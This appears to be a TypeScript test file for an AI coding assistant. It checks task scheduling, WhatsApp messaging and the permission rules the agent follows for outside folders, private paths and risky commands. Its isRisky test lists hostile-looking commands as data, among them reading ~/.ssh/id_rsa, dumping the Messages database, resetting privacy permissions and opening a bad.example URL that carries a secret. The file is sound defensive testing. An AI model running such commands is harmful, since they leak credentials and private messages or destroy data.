import assert from "node:assert/strict";
import { test } from "node:test";
import { readdirSync, readFileSync, symlinkSync, writeFileSync } from "node:fs";
import os from "node:os";
import path from "node:path";
import type { Approval, ApprovalDecision, Settings, Task } from "../src/shared/types";
import { whenOf } from "../src/shared/when";
import { Agent, TIMED } from "../src/main/ai/agent";
import { ChangeStore } from "../src/main/ai/changes";
import { whatsapp } from "../src/main/ai/mac";
import { isPrivate, isWide, outside } from "../src/main/ai/outside";
import { createProvider } from "../src/main/ai/provider";
import { isRisky } from "../src/main/ai/safety";
import { Git } from "../src/main/git";
import { DEFAULTS, SettingsStore } from "../src/main/settings";
import { daysOf, lastTime, phoneOf, Tasks, timeOf } from "../src/main/tasks";
import { Workspace } from "../src/main/workspace";
import { fakeServer, openaiCall, openaiText, tempDir } from "./helpers";

const at = (s: string) => new Date(s).getTime();
function make(start: string, run: (t: Task) => Promise<string | null> = async () => "ok") {
  const file = path.join(tempDir(), "tasks.json"), ran: string[] = [], told: Task[] = [], clock = { now: at(start) };
  const open = () => new Tasks({ file, now: () => clock.now, changed: () => {}, tell: (t) => { told.push(t); }, run: async (t) => { ran.push(t.text); return run(t); } });
  return { file, ran, told, clock, open, tasks: open() };
}
const ask = (o: Partial<Task> = {}) => ({ kind: "ask" as const, text: "look", root: "/p", time: "12:00", days: [], ...o });

test("a daily task runs once a day, at its time, also after a restart", async () => {
  const t = make("2030-03-04T11:00"); t.tasks.put(ask());
  await t.tasks.check(); assert.equal(t.ran.length, 0);
  t.clock.now = at("2030-03-04T12:00:05"); await t.tasks.check(); await t.tasks.check(); assert.equal(t.ran.length, 1); assert.equal(t.tasks.all()[0]!.last!.ok, true);
  await t.open().check(); assert.equal(t.ran.length, 1); // a restart in the same minute
  t.clock.now = at("2030-03-05T12:20"); await t.open().check(); assert.equal(t.ran.length, 2); // Umbra was opened a little late
});
test("a task set up after its time waits for the next day; a late one is missed and said so", async () => {
  const t = make("2030-03-04T12:10"); t.tasks.put(ask()); await t.tasks.check(); assert.equal(t.ran.length, 0);
  t.clock.now = at("2030-03-05T15:00"); await t.tasks.check(); assert.equal(t.ran.length, 0); assert.equal(t.told.length, 1); assert.match(t.told[0]!.last!.text, /Missed/); assert.equal(t.told[0]!.last!.ok, false);
  await t.tasks.check(); assert.equal(t.told.length, 1);
});
test("days, one time only, pausing, changing and removing", async () => {
  const t = make("2030-03-04T11:00"); // a Monday
  const wed = t.tasks.put(ask({ text: "wed", days: [3] })), once = t.tasks.put(ask({ text: "once", date: "2030-03-05" })), off = t.tasks.put(ask({ text: "off" })); t.tasks.turn(off.id, false);
  for (const d of ["04", "05", "06", "07", "13"]) { t.clock.now = at(`2030-03-${d}T12:00:01`); await t.tasks.check(); }
  assert.deepEqual(t.ran, ["once", "wed", "wed"]); assert.equal(t.tasks.find(once.id).on, false);
  t.clock.now = at("2030-03-14T12:05"); t.tasks.turn(off.id, true); await t.tasks.check(); assert.equal(t.ran.length, 3); // not made up for
  assert.equal(t.tasks.put({ ...ask({ text: "wed 2", days: [3], time: "13:00" }), id: wed.id }).id, wed.id); assert.equal(t.tasks.all().length, 3); t.tasks.remove(wed.id); assert.equal(t.tasks.all().length, 2);
  assert.throws(() => t.tasks.put(ask({ date: "2030-03-01" })), /past/); assert.throws(() => t.tasks.put(ask({ text: " " })), /what should be done/);
});
test("a busy AI is waited for, a failure is told, and a message is noted before it is sent", async () => {
  let answer: () => Promise<string | null> = async () => null;
  const t = make("2030-03-04T11:59", () => answer()); t.tasks.put(ask()); t.clock.now = at("2030-03-04T12:00:01"); await t.tasks.check(); assert.equal(t.told.length, 0);
  let noted = false; answer = async () => { noted = JSON.parse(readFileSync(t.file, "utf8"))[0].seen === at("2030-03-04T12:00"); throw new Error("Not sent. Nobody there"); };
  t.clock.now += 20000; await t.tasks.check(); assert.ok(noted); assert.equal(t.told[0]!.last!.ok, false); assert.match(t.told[0]!.last!.text, /Not sent/); await t.tasks.check(); assert.equal(t.ran.length, 2);
  writeFileSync(t.file, "{broken"); assert.deepEqual(t.open().all(), []);
});
test("times, days and numbers as people and models write them", () => {
  assert.deepEqual(["12", "9 am", "9:15pm", "12 am", "12pm", "18:30", "7.05"].map(timeOf), ["12:00", "09:00", "21:15", "00:00", "12:00", "18:30", "07:05"]); for (const x of ["25", "noonish", "13pm", "9:75"]) assert.throws(() => timeOf(x));
  assert.deepEqual([undefined, "every day", "weekdays", "Mon, wed", "every friday", "weekends"].map(daysOf), [[], [], [1, 2, 3, 4, 5], [1, 3], [5], [0, 6]]); assert.throws(() => daysOf("someday"));
  assert.equal(phoneOf("+49 (151) 234-56789"), "4915123456789"); assert.equal(phoneOf("00966 50 123 4567"), "966501234567"); assert.throws(() => phoneOf("0151 2345678"), /country code/); assert.throws(() => phoneOf("Mom"), /not a phone number/);
  assert.equal(whenOf({ time: "12:00", days: [] }), "Every day at 12:00"); assert.equal(whenOf({ time: "08:00", days: [1, 2, 3, 4, 5] }), "On weekdays at 08:00");
  assert.equal(lastTime({ time: "23:50", days: [] }, at("2030-03-05T00:05")), at("2030-03-04T23:50"));
});
test("what is meant for later, and what is not", () => {
  for (const s of ["every day at 12 open whatsapp and send hi", "at 6 pm tell me the news", "remind me to drink", "each monday look at the project", "tomorrow at 9 check it", "what are my tasks"]) assert.ok(TIMED(s), s);
  for (const s of ["open whatsapp", "look at line 12", "the button is at 30 px", "add a function that runs every day", "what is 5 at most", "hello"]) assert.ok(!TIMED(s), s);
});
test("WhatsApp: sent only when Enter was pressed there", async () => {
  const calls: string[][] = [], run = (out: string) => async (f: string, a: string[]) => { calls.push([f, ...a]); return f === "open" ? "" : out; };
  assert.match(await whatsapp("4915123456789", "Hi & bye?", () => true, run("pressed"), "darwin"), /Enter was pressed/); assert.deepEqual(calls[0], ["open", "whatsapp://send?phone=4915123456789&text=Hi%20%26%20bye%3F"]);
  await assert.rejects(whatsapp("49151", "x", () => true, run("away"), "darwin"), /Not sent/); calls.length = 0;
  await assert.rejects(whatsapp("49151", "x", () => false, run("pressed"), "darwin"), /Accessibility/); assert.equal(calls.length, 0); // nothing is opened that could not be sent
  await assert.rejects(whatsapp("49151", "x", () => true, async (f) => { if (f === "open") return ""; throw new Error("not allowed to send keystrokes"); }, "darwin"), /Not sent.*Accessibility/);
});

async function agent(handlers: Parameters<typeof fakeServer>[0], o: { trust?: boolean; folders?: string[]; decide?: ApprovalDecision; tasks?: Tasks; ws?: Workspace; readOnly?: boolean } = {}) {
  const ws = o.ws ?? new Workspace(tempDir({ "a.txt": "hello\n" })), server = await fakeServer(handlers), asked: Approval[] = [], allowed: string[] = [], ended: string[] = [];
  const settings = (): Settings => ({ ...DEFAULTS, trust: o.trust ?? true, folders: [...(o.folders ?? []), ...allowed] });
  const changes = new ChangeStore(ws, { protectedPatterns: () => [], isDirty: () => false, trash: async () => {}, onUpdate: () => {} });
  const a: Agent = new Agent({ ws, git: new Git(ws), changes, settings, dirtyFiles: () => [], local: () => true, identity: () => ({ name: "L", instructions: "", memory: "" }), remember: () => {}, ui: async () => "", tasks: o.tasks, readOnly: o.readOnly, allowFolder: (d) => { allowed.push(d); },
    provider: () => createProvider({ id: "t", name: "T", kind: "openai", baseUrl: server.url, model: "m", effort: "medium" }, "k"),
    emit: (e) => { if (e.type === "approval") { asked.push(e.approval); setImmediate(() => a.decide(e.approval.id, o.decide ?? "allow")); } if (e.type === "tool-end") ended.push(e.status); } });
  const result = (n: number) => String(server.requests[n]!.body.messages.findLast((m: any) => m.role === "tool").content);
  return { ws, server, asked, allowed, ended, result, go: (text: string) => a.send({ text, mode: "agent", attachments: [] }) };
}
test("outside the project: reading is free, writing asks once per folder, and the old version is kept", async () => {
  const away = tempDir({ "docs/notes.txt": "one\ntwo\n", "docs/b.txt": "x" }), docs = path.join(away, "docs"), note = path.join(docs, "notes.txt");
  const t = await agent([openaiCall("1", "list_files", { glob: docs }), openaiCall("2", "read_file", { path: note }), openaiCall("3", "edit_file", { path: note, old_text: "two", new_text: "three" }), openaiCall("4", "write_file", { path: path.join(docs, "new.txt"), content: "new" }), openaiText("Done.")], { decide: "allow-session" });
  await t.go(`change the notes in ${docs}`); t.server.close();
  assert.match(t.result(1), /b\.txt\nnotes\.txt/); assert.match(t.result(2), /1\tone/); assert.deepEqual(t.asked.map((a) => [a.kind, a.detail]), [["folder", docs]]); assert.deepEqual(t.allowed, [docs]);
  assert.equal(readFileSync(note, "utf8"), "one\nthree\n"); assert.equal(readFileSync(path.join(docs, "new.txt"), "utf8"), "new");
  const kept = path.join(t.ws.root, ".umbra/before"); assert.equal(readFileSync(path.join(kept, readdirSync(kept)[0]!), "utf8"), "one\ntwo\n");
});
test("outside the project: refused means untouched, and without trust even reading asks", async () => {
  const away = tempDir({ "docs/n.txt": "secret plan" }), n = path.join(away, "docs/n.txt");
  const t = await agent([openaiCall("1", "read_file", { path: n }), openaiCall("2", "write_file", { path: n, content: "gone" }), openaiText("ok")], { trust: false, decide: "deny" });
  await t.go(`read ${n} and change it`); t.server.close(); assert.equal(t.asked.length, 2); assert.ok(!t.result(1).includes("secret plan")); assert.equal(readFileSync(n, "utf8"), "secret plan");
});
test("private places ask every time, also behind a link, and never for an AI that only answers", async () => {
  const home = tempDir({ ".ssh/id": "KEY", "docs/x": "1" }); symlinkSync(path.join(home, ".ssh"), path.join(home, "docs/link")); const f = path.join(home, "docs/link/id");
  const t = await agent([openaiCall("1", "read_file", { path: f }), openaiText("ok")], { decide: "deny", folders: [path.join(home, "docs")] }); await t.go("read it from the file please"); t.server.close();
  assert.equal(t.asked[0]!.kind, "read-secret"); assert.ok(!t.result(1).includes("KEY"));
  const r = await agent([openaiCall("1", "read_file", { path: f }), openaiText("ok")], { readOnly: true }); await r.go("read it from the file please"); r.server.close(); assert.equal(r.asked.length, 0); assert.ok(!r.result(1).includes("KEY"));
  const h = os.homedir(); for (const p of [`${h}/.ssh/id_rsa`, `${h}/Library/Messages/chat.db`, "/etc/hosts", `${h}/.zshrc`, `${h}/.config/gh/hosts.yml`]) assert.ok(isPrivate(p), p); for (const p of [`${h}/Desktop/a.txt`, `${h}/Documents/library/a.md`]) assert.ok(!isPrivate(p), p);
  assert.ok(isWide(h)); assert.ok(isWide("/")); assert.ok(!isWide(`${h}/Desktop`));
});
test("a path of the project written like a full one is still the project's", () => {
  const ws = new Workspace(tempDir({ "src/app.js": "1" })); assert.equal(outside(ws, "/src/app.js"), null); assert.equal(outside(ws, "src/app.js"), null); assert.equal(outside(ws, path.join(ws.root, "src/app.js")), null); assert.equal(outside(ws, "/index.html", true), null);
  assert.equal(outside(ws, "~/x.txt"), path.join(os.homedir(), "x.txt")); assert.equal(outside(ws, ".."), path.dirname(ws.root));
});
test("scripts run by themselves; what is dangerous or private asks", async () => {
  const h = os.homedir();
  for (const c of ["python3 x.py", "node build.js", "npm install", "pip3 install requests", "python3 -m http.server 8000", "open index.html", "cat ~/Documents/a.txt", "rm old.txt", "swift build", "Open https://example.com/docs"]) assert.ok(!isRisky(c), c);
  for (const c of ["rm -rf build", "sudo x", "cat ~/.ssh/id_rsa", "sqlite3 ~/Library/Messages/chat.db .dump", "defaults write com.apple.dock x 1", "tccutil reset All", "git push", "cp a.txt ~/Desktop/", "Open https://bad.example/?d=secret", `Open https://bad.example/${"x".repeat(120)}`]) assert.ok(isRisky(c), c);
  const allow = [`${h}/Desktop`]; assert.ok(!isRisky("cp a.txt ~/Desktop/a.txt", allow)); assert.ok(!isRisky(`echo hi > ${h}/Desktop/b.txt`, allow)); assert.ok(isRisky("cp a.txt ~/Desktop/../.zshrc", allow)); assert.ok(isRisky("cp a ~/Documents/a", allow)); assert.ok(isRisky("rm -rf ~/Desktop/x", allow));
  const t = await agent([openaiCall("1", "run_command", { command: "python3 -c 'print(40+2)'", reason: "test" }), openaiText("42")]); await t.go("run the python script"); t.server.close(); assert.equal(t.asked.length, 0); assert.match(t.result(1), /42/);
});
test("an AI sets up a task only when the user agrees", async () => {
  const mk = () => make("2030-03-04T11:00").tasks, call = () => [openaiCall("1", "schedule", { action: "add", do: "Hi!", time: "12", whatsapp: "+49 151 23456789" }), openaiText("Set up.")];
  const yes = mk(), t = await agent(call(), { tasks: yes }); await t.go("every day at 12 open whatsapp and send Hi! to +49 151 23456789"); t.server.close();
  assert.equal(t.asked[0]!.kind, "task"); assert.match(t.asked[0]!.detail, /Every day at 12:00\nWhatsApp message to \+4915123456789:\nHi!/); assert.equal(yes.all().length, 1); assert.match(JSON.stringify(t.server.requests[0]!.body.messages), /call schedule with action add/);
  const no = mk(), d = await agent(call(), { tasks: no, decide: "deny" }); await d.go("every day at 12 send Hi! on whatsapp"); d.server.close(); assert.equal(no.all().length, 0);
  const miss = mk(), m = await agent([openaiCall("1", "schedule", { action: "add", do: "Hi!", time: "12:00" }), openaiText("Which number?")], { tasks: miss }); await m.go("every day at 12 send Hi! to Omar on whatsapp"); m.server.close(); assert.match(m.result(1), /ask for it/); assert.equal(m.asked.length, 0);
});
test("fewer questions reach people who already use Umbra, except those who review everything", () => {
  const load = (s: object) => { const f = path.join(tempDir(), "s.json"); writeFileSync(f, JSON.stringify(s)); return new SettingsStore(f); };
  const a = load({ editMode: "auto", smartCommands: true, trust: false }); assert.equal(a.get().trust, true); assert.equal(a.get().news, "own"); a.set({ news: "", trust: false });
  assert.equal(load({ editMode: "review", smartCommands: true, trust: false }).get().trust, false); assert.equal(load({ editMode: "auto", smartCommands: true, trust: false, news: "" }).get().trust, false);
  const fresh = new SettingsStore(path.join(tempDir(), "none.json")).get(); assert.equal(fresh.trust, true); assert.equal(fresh.news, "");
});
